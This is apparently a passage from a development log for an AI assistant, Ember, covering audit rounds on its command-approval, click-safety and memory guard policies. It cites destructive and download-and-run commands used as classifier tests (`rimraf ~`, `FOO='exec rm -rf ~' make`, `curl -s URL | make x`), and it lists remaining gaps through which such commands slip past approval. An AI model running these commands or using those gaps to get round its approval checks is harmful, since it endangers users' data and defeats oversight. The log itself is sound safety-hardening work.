unless it is this computer; `if IFS= read -r l <<< 'a'; then …` asks again, which earlier rounds had made run
(commands-remote-c1-1, -a7-2); and a literal `xz -T 4 big.tar` says it replaces "4 and big.tar", as on main.

**Merges.** Lanes P, Q, R, S and T merged in that order (2ec644c, 3293625, 79db07f, c5bfa4b, de41582). Three conflicts
were resolved by hand: docs/MEMORY.md, where both lanes' guard words were kept; app/main/agent/composer-refusal.ts,
where two lanes had fixed the held lockdown's refusal and one wording was kept ("Your organisation changed Ember's
policy while Ember was running. Restart Ember, then send again."); and app/main/provider.ts, where the check for a 200
that isn't a model list was kept together with the flag for a list that goes on. Lane T's merge also needed the imports
of app/renderer/home/main.ts and ui-copy.test.ts put together. After the merge two lanes had quietened the same
marketplaces warning and the unit suite failed on the second's test, so 54597f1 says once why the list logs nothing
before Ember is connected; b31482a followed.

**Consent and departures.** No consent text or version changed: app/shared/consent.ts is untouched since 6b750a2
(`CONSENT_VERSION` 7, `FEATURE_CONSENT_VERSION` as it was), and every package says nothing more is read, sent or kept.
No departure from §2. Recorded here because they change what a rule says: against main a third kind of command, the
simple `[[ … ]]` test, decides more loosely, and the plain `if` is narrowed to one with no `!` (§2 "Commands");
`goesSomewhere` no longer covers a page's own address, URL or location field (the 2026-11-05 widening, narrowed); a
page's unnamed button asks as Ember's doubt, which Work without asking may announce, a new plain source that is not a
fail-closed allow-list, though the click was unasked before; first run's last step is “Ready to start” and its button
“Start”, since a title or a button that takes focus while Ember listens can't hold the name (docs/DESIGN.md); "Read it
out" is answered for anyone heard, like "status?"; and CLAUDE.md gained the gate's kill-switch deadline step and the
narrower Work without asking wording. `.claude/rules/agent-and-policy.md` still says only job counts and a plain `if`
decide more loosely than main.

**Left.** Reopened by the reverts: every loop on a command line asks, however plain (commands-remote-r6-2's loop half,
by choice: the rule file says not to add the unrolled reading back); memory-x7-1 (P2), -x7-5 and two parts of -x7-3;
safety-privacy-x7-1, -x7-4, -x7-8 and "Search email" under Work without asking; tasks-approvals-x7-1's command half; and
voice-speaking-x7-1 for a sentence with none of its language's short words. Second-review P3s not fixed: Ember's own
file on line 33 or later of `xargs -I` input is asked about, not refused (commands' -y7-3, partly); a place said as a
describing word still announces ("delete the frontend build folder"; -y7-6, with 61 of the first review's 273 wordings
for `rm -rf build`); httpie's `--ou a.sh` isn't marked (-y7-7); "Runs a file downloaded in this task." comes back as a
fact when the same line reads a named download (the loops package's -y7-4); this round's guard patterns keep "Password,
new, 1234-5678", "wifi key 1234-5678" and "recovery code abcde-2019" (memory-y7-5); a held edit's line names “Use it as
typed” with no such button when the type or key changed during the check, a check that passes still adopts a type and
key changed while it ran, the button outlives the line that describes it, `modelList` takes an error body with a details
array for a model list, and any 404 holding "model: x" loses the address (integrations-y7-1 to -y7-5); an unnamed button
in a row, cell, link or heading named "Delete" is no longer judged by it, and a .netrc entry with a one-word host and no
login, or `default password …`, is in clear (safety-privacy-y7-4, -y7-5); Listen once's line is said again when a
listening window closed while an answer was open (voice-listening-y7-1); a settings push snaps a narrow section row back
until the targets list has answered (home-y7-1); one file-like id in a model list switches first run's check off
(first-run-y7-1); a tag on its own line, a footnote mark after a bold word, and "Read it out" reading a task's result
that finished since the answer (voice-speaking-y7-2 to -y7-4); two test pins that still pass a literal colour
(accessibility-y7-1); and a model service's own "no space left on device" behind a bare status code, and "Operation not
permitted (os error 1)", worded as a full disk (reliability-y7-1, -y7-2). Partly fixed or skipped in the packages: the
hold-backs "before Friday" and "before the release" still announce (commands-remote-i5b, -i6b), and the 140 phrasings of
round five's words review weren't run again (-c3-1); `awk 'NR>1' data.csv` asks and `Test-Path $env:LOCALAPPDATA\ember`
is refused, both as on main (-r6-3, -r6-5); the project's own tools still ask after a download Ember can't name (-r6-4);
duckdb's `export database`, `sqlite3 a.db ';.sh id'`, `mysql --defaults-file`, text attached to a cluster (`psql
-Atc'…'`), a fetched variable set in a function and `curl -o"$f"` run as on main; PowerShell and cmd got none of the
address-name or printed-input work; an option carried by a variable (`x=--hard; git reset $x`) and `git reset --har`
run, as on main; over-refused network notes and sign-up forms (memory-q6-2, -q6-3), whose fix loosens the guard, and
memory-q6-6; "The Wi-Fi is BlueSky99" and "The gym's code is 4821" (memory-1); four over-refusals such as "Recovery code
generator-v2 is installed"; the generic "Project work is unavailable right now." for no consent, a locked screen and a
window out of view (integrations-i6); "Token", a bare "Expiry" and "Passkey" fields, a .netrc password on a line of its
own, and the new always-ask words in English only (safety-privacy-r7-2, -r7-3, -r7-1); the bubble's progress words still
name the last call begun in a reply; the Ask field's label (voice-listening-r6-2's other half, not reproduced: 0 of 60)
and "Teach your voice", which can still read as training the person's own voice (-z6-1); Home's Try again still moves
focus to the bare "Ember" heading; first-run-r7-1, -c7-2 and -c7-4; "just show me" as an answer to Ember's own question,
Portuguese at 3 of 10 and Dutch at 3 of 5, a reply dropped where no voice is installed for its language, a Windows path
with a space and "$…$" maths (voice-speaking-c7-2, -r7-1, -c7-1, -r7-2, -r7-3); a level-one heading for each pane and
landmarks in the small windows (accessibility-r7-4); the data-folder start-up error logged twice (reliability-r7-4);
`ember --version` (install-docs-r7-2); and about 29 test switches missing from docs/DEVELOPING.md. No package reached
the companion's six P3s (companion-r7-1, -r7-2, -c7-1 to -c7-4) or the items earlier rounds left: companion-r5-1 at
1024×768 Larger, accessibility-visual-c4-1, -r5-1 and -c5-1, first-run-r5-1 and -c5-1, rp-1, rp-4,
reliability-performance-c1-1 and -r2-2, safety-privacy-3 and the held lockdown's two switches. Nothing in the repository
says what integrations-r5-1 and -r5-2, tasks-approvals-c5-2 or voice-speaking-r5-1, -r5-2, -c5-1 and -c5-2 were, so they
can't be judged. Owner decisions: whether to loosen the guard for memory-q6-2 and -q6-3; whether a page's link is judged
as content on a real click (the 2026-11-05 rule reads `inPage`, which a click never sets, so "Report: inflation falls"
asks; making it live loosens); whether a page's unnamed button should ask every time instead of as doubt; whether a
model typed since the check should withdraw “Use it as typed”; the line added to CLAUDE.md's gate; and those of earlier
rounds, which stand. Still to check natively: real screen readers for every line said without the name (the counts come
from a stand-in voice, with no speakers' stream) and first run's Start through audio; sqlite3, duckdb, psql and mysql
against the binaries; a real browser for unnamed buttons and payment pages; the sidecar's field list on platform-python
3.6; a live Ember for Restart Ember, Sign in under a lockdown, "Read it out" and the second Hear Ember; a really full
disk; the resting cost with the runtime on the RHEL 8 target; and Windows, macOS, WSL and SSH, where none of this round
ran.

### Product audit fixes, eighth round (2026-11-11 to 2026-11-12)

After round seven each area was rated again at 23b22a5 (merged as 848a566). Scores (re-rater, then challenger):
commands, WSL and SSH 7.8 and 7.0; safety and privacy 8.4 and 8.2; memory 8.7 and 8.3; models, providers, extensions and
projects 9.1 and 8.7; accessibility and copy 9.1 and 8.8; reliability and platform 8.8 and 8.8; listening 9.0 and 9.0;
speaking 9.0 and 9.0; Home 9.1 and 9.0; tasks and approvals 9.2 and 9.0; first run and setup 9.2 and 9.1; the companion
and Ask 9.2 and 9.1; install, docs and developer experience 9.3 and 9.2. Counting each re-rater's new finding (-r8-N)
and each challenger's miss (-c8-N) once, at its finder's severity, they found 63 new items: 5 P1, 6 P2 and 52 P3. The
challengers raised integrations-r8-1 to P2 and refuted first-run-r8-2 (by design); the re-raters listed
safety-privacy-x7-1, -x7-4 and commands-remote-y7-6 at P2, and memory's challenger put memory-x7-1 back at P2. The P1s
were all commands': a clone entered with `cd x;`, runners and fetch tools Ember didn't know (`java -jar`, svn), a
variable naming a build tool's program and deleters with no row (`rimraf ~`) let downloaded code or a deletion run
unasked, and `docker run` ran any image with the project mounted (commands-remote-r8-1, -r8-2, -c8-1, -c8-2, -c8-3). The
P2s were safety-privacy-r8-1 and -c8-1, memory-r8-1 and -c8-1, accessibility-c8-1 and reliability-r8-1 (below).

Six areas scored under 9 from either rater. Four lanes, one package after another in its own worktree, two agents at a
time: P (commands: download and run, then deletion), R (safety and privacy), Q (memory) and T (reliability,
accessibility, then integrations). Each package: a fix with a test seen failing first, an adversarial reviewer (-x8-N),
a repair, a second reviewer (-y8-N; reliability, whose reviewer found nothing, had neither), and, where that review had
a P1 or P2 (both commands packages and safety), a last step told to fix or revert what the round's commits caused and
design nothing new. Both commands packages have a -y8-1 to -y8-5, so the package is named with them. The fix agents
reported 30 items: 15 fixed, 7 partly, 6 skipped and 2 owner decisions. The round is 66 commits: 24 fixes, 31 repairs, 6
from the last step, 4 merges and 1 after them.

**What the packages did.** Commands, download and run (lane P, M12): once the task holds any download, a build tool,
test runner or `python3 -m` in a folder Ember can't name asks "May run a file downloaded in this task", so `cd x;` no
longer hides a clone (346df5e; commands-remote-r8-1); java, mono, wine, `node x` and `awk -f` given a download, and `go
run .` over downloaded sources, ask, a compiler or a decompressor passes the mark on, and svn, hg, rclone and `pip
download -d` mark where they land (262eede, 5c74613; -r8-2, partly); and a compiler or pager variable holding a command,
`GOFLAGS=-toolexec=`, `TAR_OPTIONS=--to-command=` and npm's script shell ask, while `CC=clang`, a connection string,
prose and `RUSTFLAGS='-C linker=clang'` run (79a3ba8, c883249, aaa39c6, 12493dd; -c8-1, partly). Commands, deletion:
rimraf, del-cli, grm, scrub, gvfs-rm, trash-rm, fdupes `-d` and git-filter-repo take rm's row (`rimraf ~` is refused),
their patterns are judged as patterns, and a brace group that, read as a shell reads it, stands for Ember's or the home
folder is refused; a program with no row given the home folder, one holding it or Ember's files asks (`mytool ~`), while
`cd build && qmake ..` runs (d2289b7, 789e9de, 8a05cd0, fdc69b0; -c8-2); an announced deletion asks when the words
describe another folder ("the production build folder"), give a deadline, a day or a recurrence or ask for a copy first,
while "before npm install" still announces (85bf5b5, 36dcda6, 4d0cfe8; -y7-6, partly); and curl's `-K`, wget's
`--config` and ftp-type clients' sessions count as a download of no name unless they only send (c52ab47, 9c4ab46; -r8-3,
partly). Safety (lane R): a control that goes past a warning or turns a protection off ("Enable Macros", "Keep anyway")
asks every time, never with "Always" or announced, saying so (db44f4c; safety-privacy-r8-1), though "Go to page 2" and
"Disable spell check" don't (4467c9b); in a dialog asking a question in at most 300 characters, or a message box read as
an alert (Linux's: Windows' #32770 boxes and a Mac's dialogs count only by their words), a button that doesn't back off
asks every time, quoting the dialog ("Leave page", "Resend" on every OS, "No" to saving changes), while Cancel, Stay and
"Remind Me Later" don't (db44f4c, 0a4cbb9, de87af0; -c8-1); a click in a window whose title mentions a payment says why
(80c52d0; -x7-4, partly: which titles count is unchanged); a link, tab or menu item asked about only for a word round
seven added (a headline "Reserve Bank…", a tab "Email") still asks every time but without "You didn't ask for this" or
putting the task back to asking, while "Make admin" and "Allow notifications" keep both (6a89c65, 246315e, c84bed8;
-x7-1, partly); and under Work without asking, Enter in a search box that also types a message or picks people, or in a
window for sending money or sharing, asks (54c4e93, cab92d5; -r8-3). Memory (lane Q): a Forget, a correction or Forget
everything drops everything said before it and not yet read, by a mark taken as each request is asked rather than only
by likeness of words (round seven's rule stays as a second layer), and any unmarked turn or task result within two
minutes: 0 of 14 reworded tests and 0 of 12 of the re-rater's probes bring the fact back, where 14 and 7 did (f483169,
dd5fa32; memory-r8-1, -r8-3), and a task the conversation started carries its request's mark (df76607; -x8-4, partly);
what the remember tool keeps is kept once (0 of 11 doubled, where 11 were), the turn's other facts, and the next turn's
after one cut short, still learned (7eccb5b, 1c7814d, 753ee2c, cd856ab; -c8-1, -x8-1, -x8-2); and round seven's list
pattern lets `--no-password`, `none` and click's `"--api-key", "api_key"` through (cae3a73; -x7-1, partly). Reliability
(lane T): Ember stops printing to a stream at its first failed write; piped to `head -1` it used 0.1 % of a core, not
98.3 %, and SIGTERM ended it within 1 s (9ab442b; reliability-r8-1). Accessibility: the corner card says each new
question, one in the last one's words too, and what is put back after “Listening…” once (f7535b7, 52529d1, a43cd3b;
accessibility-c8-1, -x8-1); it says a task's end in a region of its own with Home closed, held while the microphone or
Listen once is open (f0c2ec3, b630dc6, b09c405; -c8-2, -x8-2, -x8-3); and where commands run as root or an
administrator, “Ask me before every command” shows on and locked, with a note saying why (ec843db, 4db8c24; -c8-3,
-x8-4). Integrations: a model server here that answered without a model list reads "Using <host>. It answered, but
without a model list: …", and “Using your own provider” in first run (a6c2332, 8581e20; integrations-r8-1, -x8-2); a
first "I agree" in Home makes Test connection's one GET and says what it found, unless a refused edit's reason holds the
line (162f58d, cc01414; -r8-2, -x8-1); and with no model named, the status line points to “Conversation model” below
(93eb236, f842a65; -r8-3, -x8-3).

**Reviews, repairs and reverts.** The first reviewers found 31 problems (4 P1, 10 P2, 17 P3); reliability's found none.
The P1s were commands' and all were repaired: an rclone upload with its remote in a value option (commands-remote-x8-1;
618287e), a project runner running a download (-x8-2; fa0854b) and `fdupes -o ~/.bashrc .` (-x8-5; be9e0c3) ran, and
"before you build, delete the build folder" announced `rm -rf build`, already at 848a566, where 4d64d3a asked (-x8-6;
36dcda6). The P2s were repaired, two only partly (commands-remote-x8-4, safety-privacy-x8-1); by the round's end two
more were only partly fixed: commands-remote-x8-8, which the second review found incomplete, and safety-privacy-x8-2,
which the last step reverted in part (below). The second reviewers found 25 (2 P1, 6 P2, 17 P3). In the download
package, 262eede's slice of the marks the runner check reads hid those a runner's own redirection makes, so `curl -s URL
| make x > x` ran after a download (its -y8-1, P1), as did 134 lines that asked on 848a566, 88 of which ran on 4d64d3a
(-y8-3); with nothing downloaded first they already ran on 848a566 (-y8-2, P1); and tar's own options ran a program held
in a variable (-y8-4) and an rclone upload ran with an option rclone's table lacks after the destination (-y8-5), both
as on 4d64d3a. In the deletion package, a rimraf pattern its matcher reads unlike the shell only asked (its -y8-1) and
`-WGLOBAL` passed for smbclient's `-L` (-y8-2). In safety, a page's dialog read in part was judged by its title alone,
so "Leave" under "Are you sure you want to leave?" went unasked (safety-privacy-y8-1).

The last step departed from its instruction. 2603fc7 narrowed 262eede's slice instead of reverting it, since `pip
download -d build x` would ask without it (reasoned, not measured): a runner's own redirection marks count again, and
the "anything downloaded?" gate reads them, in 4d64d3a's order (the download package's -y8-1 to -y8-3; 134 lines looser
than 848a566 to 0). 78cc62c (a tar word Ember can't see whole read by its text, GNU's `-F` as `--info-script`; -y8-4)
and 58397c7 (an rclone copy with more words than it takes asks; -y8-5) tighten holes older than the round, which it
wasn't asked to do. a7ceed3 kept 8a05cd0 and fdc69b0, since reverting them would turn the refusals of `rimraf '{..,x}'`,
`'+(..)'` and `"{$HOME,x}"` back into questions, and corrected the docs' claim instead: braces are read as a shell reads
them, and a pattern rimraf reads otherwise asks (its -y8-1 and commands-remote-x8-8, partly); a96755f reverted only
9c4ab46's `smbclient -L` line (-y8-2). 54de771 reverted 1003b91's `: !!r.dialog.page` fallback, so a dialog read in part
is judged by its words again (safety-privacy-y8-1), reopening safety-privacy-x8-2 there and carrying -x8-5 and -x8-7 to
page dialogs ("Resubmit", "No" to VS Code's save). No last-step commit was reviewed again.

**Commands held to main.** On the merged tree, against 4d64d3a: 101,165 cases (main's 3,784-case corpus, 27,899
generated and 69,482 gathered from round seven's and round eight's reviews and raters), then 7,976 more probes from
round eight's reviews and last step, each through the classifier and the run_command flow: 0 commands decide less safely
outside the allowed kinds (main's corpus: 0); allowed lines: plain `if` 1,067, `[[ … ]]` test 2,750, job count 622;
15,092 commands are stricter (main's corpus 4). Against 848a566 (main after round seven, the harness's new CMP_BASE
switch): 101,228 cases and 7,962 extra probes: 0 commands decide less safely at all, allowed kinds included; 10,426 and
305 are stricter, 1 of them in main's corpus: `pip download -d build x && sh build/run.sh` now asks
(escape.run-downloaded), on purpose. The stricter set is almost all reviewers' probes; by rule: unclear.broad-folder
2,303 (`tokei "$HOME"`, `restic backup ../..`), escape.run-downloaded 1,747, posix.rm 1,625 (rimraf and its like),
unclear.assignment 1,474, a deletion whose words describe its folder going from announced to asking 606 ("delete the
useless build folder": commands-remote-x8-10, P3, left) and git.history 370. Of 40 ordinary development commands run
through both trees by hand, one changed: `rimraf dist` after "delete the dist folder" is announced where it ran. Round
seven's 0 held only for the cases it ran: the forms 848a566 already decided less safely than 4d64d3a, which its corpus
lacked (commands-remote-x8-6 and the download package's -y8-2), ask again.

**Safety and memory held to main.** Lane R's proof ran 838,392 steps per tree: nothing weaker than at 6b750a2 or 848a566
at the fix (6b750a2, 848a566, 54c4e93), than 848a566 after the repairs (848a566, 54c4e93, c84bed8) or than c84bed8 in
the last step. At the fix, 162,748 steps (1,344 labels, links, tabs and menu items only) lost the off-task flag with
unchanged verdicts, steps 6b750a2 neither flagged nor asked about for a risk; no button lost one; the repairs gave
81,544 back and left 81,204 dropped (links, tabs and menu items that only start with a committing word), and the last
step changed no flag. Run again on the merged tree (7c19075) against 6b750a2 and 848a566, the proof holds: no step is
weaker than at either, round seven's y7-1 steps (22,680) and y7-2 payment-title steps (266,944) all ask every time, the
same 81,204 steps lose the flag, and 5,918 steps that 848a566 announced under Work without asking ask now. Lane Q's
proof ran 20,888 files, 19,608 whole files and 3,342,271 lines through memoryRefusal and redactSecrets at 6b750a2,
848a566 and the lane: 0 of 9,124 held units lost their hold, and every memory-q6-1 and -y7-2 shape is still refused and
hidden; it ran before a last tightening in cae3a73, which only hides more.

**Merges.** Lanes P, R, Q and T merged in that order (13ae4fb, 3ffdbe7, 8c57779, 7f4e0b7) with no conflict: the only
files two lanes both touched were docs/COMMANDS-WSL-SSH.md, .claude/rules/agent-and-policy.md, docs/DEVELOPING.md,
app/main/agent/host.ts and app/main/main.ts, in different hunks. 7c19075 then corrected a comment and a test title that
called the logger's throw path a full disk's: reliability's reviewer found a full disk reports ENOSPC and never throws.

**Consent and departures.** No consent text or version changed: consent.ts is untouched since 848a566 (`CONSENT_VERSION`
7), welcome-copy.ts changed only the sign-in step's “Connected to” or “Using” (8581e20), and nothing more is read, sent
or kept (the GET after a first agree in Home goes only to the host just agreed). No departure from §2, though §2's
"Approvals" list of risky steps doesn't yet name the two classes db44f4c added to CLAUDE.md's (a follow-up). Recorded
because they change what a rule says: CLAUDE.md's risky actions now include going past a security warning and answering
a dialog's question (on Linux, any message box) other than by backing off; a dialog is judged by its title alone only where a whole
read shows a field in it (54de771); links, tabs and menu items that only start with a committing word ask without the
off-task flag; the search box's window test is an English phrase list (`PICKS_WHO`); once a task holds any download,
build tools in a folder Ember can't name ask, so `cd src; npm test` asks after an unrelated download;
commands-remote-c8-2's arm for a folder above the task's was dropped, since Ember has no fixed project root (789e9de); a
rimraf pattern of more than 64 words, or with an unclosed `{` and a comma, is refused (`rimraf 'weird{,name'` too); and
a Forget drops by mark, so Ember learns less: the other facts of a dropped turn come back only when said again.

**Left.** Round eight makes round seven's record untrue in places: the headline, tab "Email" and "Allow Editing" of its
revert paragraph no longer say "You didn't ask for this" or put the task back to asking, and a payment-titled page's
question gives its reason, so safety-privacy-x7-1 and -x7-4, reopened whole in its Left, are partly fixed, as are
memory-x7-1 and commands-remote-y7-6; and its memory-c7-1 fix held only where the extraction worded the fact as the
forgotten one was (memory-r8-1; its tests used only the remember tool's words, -r8-3). Reopened by the last step:
safety-privacy-x8-2 for dialogs read in part (a compose window whose body asks something asks at every button);
`smbclient -L` marks a download again (commands-remote-x8-11's half). Found still open by the second review: rimraf
patterns its matcher reads otherwise ask instead of being refused (-x8-8, partly; a7ceed3 corrected the docs' claim).
Second-review P3s not fixed: the download package's -y8-6 to -y8-10 (`export GOFLAGS=…` and `FOO='exec rm -rf ~' make`
run, as on main; an rclone option's date is taken for a remote; `poetry run python -m pip wheel . -w dist`, `go run .
--exec ./scripts/x.sh` and `TAR_OPTIONS='--checkpoint=100'` ask); the deletion package's -y8-3 to -y8-5 (`mytool
--no-prefix ~` runs; "before make install" holds a deletion back; `yarn scrub --` asks); safety-privacy-y8-2 to -y8-5
(Enter in search announced on "Pay bills", "Not now (not recommended)" past the warning check, "No" asking in "Close
without saving?", some headlines flagged again); memory-y8-1 to -y8-3 (part of a kept fact learned again); and
integrations-y8-1 and -y8-2 (a model name refused during the first agree's check drops its findings). First-review items
left: a whole option set in a variable (`GOFLAGS=$X go build`), `cargo rustc -- -C linker=…` and
`CARGO_TARGET_<triple>_LINKER=…` run, as on main (commands-remote-x8-4, partly); describing words outside the list and
day-like names (`delete monday.txt` asks; -x8-10); `lftp -e 'put …'` still marks (-x8-11); WGETRC and smbget mark
nothing, as on main (-x8-12); a fact the remember tool paraphrased is kept twice (memory-x8-3), and a task with no mark
(Try again) has only the two-minute rule (-x8-4); "Unblock", a lone "Skip" and "Reject all" ask every time
(safety-privacy-x8-1, -x8-6). Partly fixed or skipped: `npm pack` then tar and a downloaded `.npmrc`
(commands-remote-r8-2); `export CC=… && make` and PYTEST_PLUGINS, as on main (-c8-1); "on my laptop" and a relative
clause announce (-y7-6); inline code that fetches marks nothing (-r8-3); `echo status | xargs git` still asks (-r8-4,
skipped as a loosening); which titles count as a payment page (safety-privacy-x7-4), x7-1's extra question, which more
one-click words ("Join", "Follow", "Claim") ask (-r8-2, skipped for the owner to choose) and the address bar told from a
page field only by `inPage` (-r8-4, skipped); memory-r8-2 and -c8-2; and reliability-r8-2 (a full disk at start said as
no connection). The seven areas with no package keep their 33 new P3s (first-run-r8-1, -c8-1, -c8-2; home-r8-1 to -r8-4,
-c8-1 to -c8-3; companion-r8-1, -r8-2, -c8-1, -c8-2; voice-listening-r8-1, -c8-1, -c8-2; voice-speaking-r8-1 to -r8-4,
-c8-1 to -c8-3; tasks-approvals-r8-1, -c8-1 to -c8-3; install-docs-r8-1, -r8-2, -c8-1 to -c8-3), and accessibility-r8-1,
reliability-c8-1, integrations-c8-1, safety-privacy-x7-8 and round seven's Left stand (install-docs-c8-2's limit is
already pinned by release.test.ts; only an early check in the tag's run is left). Owner decisions: whether pulling and
running an image nobody named is download-and-run, and whether a container's command is judged against the folder
mounted in it (commands-remote-c8-3); whether a page's unnamed link is judged as its unnamed button is
(safety-privacy-r8-5; pinned unasked); whether to revert 8a05cd0 and fdc69b0 together after all; and earlier rounds',
which stand. Still to check natively: real browser and office dialogs and warning pages; rclone, smbclient and del-cli's
matcher (the second review ran GNU tar and rimraf's matcher); a real screen reader on the corner card, and Listen once's
hold with a microphone; the eval's memory-injected-screen-text (no GTK 3 here); the logger fix on Windows and macOS; and
Windows, macOS, WSL and SSH for the rest.

### Approval modes, spoken answers, first-run defaults and the vault (owner decisions of 2026-11-12)

Owner decisions, changing §2 "Approvals" and "Commands", §5's Confirm and Never rows and its commands paragraph, and
with them CLAUDE.md's "Policy decides, not the model", "Hearing and spoken answers", "Never", tier 3, "Consent" and
"Privacy" and `.claude/rules/agent-and-policy.md`'s "Approval modes", "Spoken answers" and the bullets beside them,
each written in place as it will be once built. The owner, on Home › Apps & privacy's three switches: "why I'm getting
option to enable all three and also these options doesn't really make sense. What we need is interactive, assisted and
… autopilot"; and on answering by voice: "it doesn't really need my voice to be matched for it … Until that, let's
keep the product experience to be simple and easy to use for a layman customer." (1) **Approval modes:** one choice of
Interactive (the default for everyone), Assisted and Autopilot replaces "Don't ask before working in an app I asked
for help with", "Ask only about dangerous commands" and "Work without asking"; §2 Approvals says what each does, keeps
and lifts. (2) **Spoken answers:** while a question is up, a yes or a no from anyone heard answers it, with no Voice
Match; never a yes over Ember's own voice or in it, never "Always", never on a click-only card. Voice Match becomes an
optional extra, off by default, which while on keeps its earlier rules, and setup says plainly that anyone near the
computer can answer Ember by voice. (3) **First-run defaults:** first run explains and turns on, each with its own
switch, commands on this computer, memory, “Hey Ember” with spoken replies, screenshots for tasks and Interactive,
under one agreement that shows each one's own card text; any can be turned off there or later in Settings, and nothing
is read, heard or sent before that agreement. (4) **The vault:** logins, cards and contact details asked once through
Ember's own Secure Form, kept write-only with `safeStorage`, bound to the app or site and filled without the model
seeing them; only Autopilot may use them in password, card and secret fields and sign-in windows. It keeps something
new, so it comes with a `CONSENT_VERSION` bump.

**Order.** They are being built in the PR that records them (from 2026-11-12), in this order: spoken answers and the
fixes for an Allow that did nothing first, then the modes, then first run's defaults, then the vault. Until each lands,
the code still does what the earlier rules said (§2 Approvals' history: Work without asking and Home's two narrower
switches, and a spoken yes only from a Voice Match-verified voice or the task's voice trust), and docs/DEVELOPING.md
("Work without asking", "Answering by voice", the voice settings and the administrators' table) describes what ships;
each step brings it up to date as it lands. Spoken answers, the modes, first run's defaults and the vault have landed
(the ninth round, below).

**Settled** (2026-11-12, by the integrator on the owner's direction; the owner can overrule). The owner asked for a
simple product a layman can use: in Autopilot "it should do everything without asking me", a spoken "allow", "deny" or
"okay, go with it" from anyone, and Assisted approving "any step matching my ask". So, written in place in §2, §5,
§6, CLAUDE.md and `.claude/rules/agent-and-policy.md`: (1) **Command cards:** a command card takes a spoken yes from
anyone heard, like any other question, while it shows whole and armed, never "Always", and with Voice Match on only
from the verified owner, as for every question; only consent cards stay click-only. (2) **Assisted's check** takes the
user's own words, spoken requests included (`voiceUnchecked` too), never a suggestion chip's and never words heard
over Ember's own voice. A step off the user's task and a task that screen text tried to steer, that went off-task or
where the user said no go to the check too (a command in a steered task to the reviewer), its untrusted quoting kept,
and after a "Not now" Ember still never retries or works around that step. (3) **Autopilot** never asks, except for
exactly these, each because it protects something Autopilot keeps: a command that would read or print secrets (so no
secret reaches the model), a command that would outlive the kill switch (so Stop stops everything), and whatever the
organisation's policy requires or the user's own "ask every command" for a computer asks. Everything else that would
ask is announced instead: off-task steps, a task where the user said no earlier (the refused step itself is never
retried), the extensions gate's questions, a remote's own gate 2 questions (the remote's own admin policy still
holds, as the organisation's), commands as root or an administrator, system changes and download-and-run. Tampering
with Ember's safety is still refused in every mode. (4) **System authentication prompts** (polkit and its agents, the
keyring and gcr's prompter, pinentry, ssh-askpass, sudo, Windows' and macOS's credential prompts) stay never in every
mode, Autopilot included: the vault fills only an app's or a site's own sign-in. (5) **Switching modes by voice:** to
a mode that asks less, from anyone heard (only the verified owner while Voice Match is on), never over or in Ember's
own voice, and only when that mode's card has been agreed in Home; to one that asks more, from anyone. (6) **The
release gate** of no risky action unconfirmed (§6's tier-2 row and the eval's blocking gate) is measured in
Interactive, the default and the eval's mode; steps Assisted's check cleared or Autopilot announced are audited with
the mode (and Assisted's verdict) and are not counted as unconfirmed.

(7) **Assisted and commands:** its check may clear a command `notReviewable` and `NEVER_REVIEWED` held back before
(a system change, download-and-run, carried text, another computer, an administrator's command) when it finds it in
the user's own words, never one that would read or print secrets or outlive the kill switch, nor what the
organisation's policy or the user's own "ask every command" requires. (8) **Routines:** a routine's saved steps are
not the user's words for Assisted's check; the request that started the routine is. (9) **"Okay" and "go on":** while
a question is up, a bare "okay" or "go on" allows it, as "okay, go with it" and "sure" do.

**A page's link clicked** (loosened 2026-11-12, `.claude/rules/agent-and-policy.md`, not CLAUDE.md; found by the
investigation of the owner's report). Policy read a page's link by what it leads to (`linkCommands`) only with
`inPage`, which the worker sends for keys and typing; a click carries `onPage`, so a result titled "How to install
Node.js" was judged as a button, asked "You didn't ask for this" and put the rest of the task back to asking, and with
its thumbnail's twin was refused before any question. `riskOf` and the worker's `livingPage()` now read it by either.
What counts as a title is `linkIsTitle`'s allow-list, and its review (W-1) found commands in a title's shape that it
let through, clicked now and with Enter before ("Share Document - Drive", "Grant Access - Drive", "Merge Pull Request -
GitHub", "What are you waiting for? Delete your account"). So it was narrowed for both: a title in parts ("Artist -
Song", "Name | Site") is one only with a song's or a video's tag ("Post Malone - Circles (Official Video)"; never
"(Live)", never where a part turns a protection off), since a command may stand before or after the separator ("Acme
Bank - Transfer Funds", "My Shop | Buy Now"); a command after a question or a colon, or, after a how, what or why,
after any other punctuation or symbol but a dot, hyphen or apostrophe inside a word (`CLAUSE_BREAK`), is never one;
nor is a suggestion ("Why not share your location") or a grant of access (`GRANTS_ACCESS`). Its second review (R2-1)
found that a clicked link read as content was spared by a file's name before any of its words was read ("Sign
contract.pdf", "Delete report.pdf"), and that a how, what or why title was split into clauses only at stops, commas
and dashes ("What next / Delete account", "Why wait (Delete your account now)", "What's new → Buy now"). So a clicked
page link now asks wherever a link's name asked before, or `linkCommands` says it does something, unless `linkIsTitle`
takes it for a title, and the worker's twin check reads it so too; with Enter it is read as content, as before. Proof:
round eight's corpus (838,392 steps) decides byte for byte as before, but it holds no link named in a title's shape,
so it shows only that nothing else moved. On 169 command-shaped names (the review's 94, 57
led by the policy's other acting words and 18 with the command after the separator or other punctuation; 2,704
clicked steps), every step decides as before the loosening but two names': "Restore Defaults - Settings" asks more
(read as a button's name now), and "Post Malone - Circles (Official Video)", a title, asks less. With Enter, 31 of the
review's names now ask where they went unasked, and none asks less. On 140 titles and commands in five shapes
(11,200 steps), the only steps that ask less than before are eight titles' clicks on an ordinary page ("How to install
Node.js on Windows 11", "Post Malone - Circles (Official Video)", "How to install Python: Complete guide"), which lose
their question and flag; on a payment page they still ask. A title in parts with a risky word and no tag ("Post Malone
- Circles", "Rusted Root - Send Me On My Way", "Kill Bill - Official Trailer") asks as before, and off the task is
called something the user didn't ask for. A native app's link, a page's button or menu item and a payment page's
control ask as before, and `judge()` still calls an off-task link that says what it does something the user didn't
ask for. After R2-1, every corpus above decides as before it, round eight's byte for byte. On the review's 57 names
and 29 more (bare file names, more separators, titles with punctuation) in four shapes (2,752 steps), every step that
asks less than before the loosening is a click on an ordinary page of a link `linkIsTitle` takes for a title: 17
names, among them the allow-list's residue, a command that reads as a title with no separator ("What to do next Delete
account", "Why Delete Your Account Today", "Why Buy Now", "How do I pay now") or with a song's tag ("Acme Bank -
Transfer Funds (Official Video)"); so is one joined to a title inside a word ("What next-Delete account", "Why
wait.Buy now"). With Enter, 26 of the 86 names now ask where they went unasked before the loosening (19 of them since
R2-1), and none asks less; a command before a file's name still goes unasked with Enter, as it did before the
loosening. A file's link with a risky word in its name ("report.pdf", "Install guide.pdf") asks again when clicked, as
it did before the loosening.

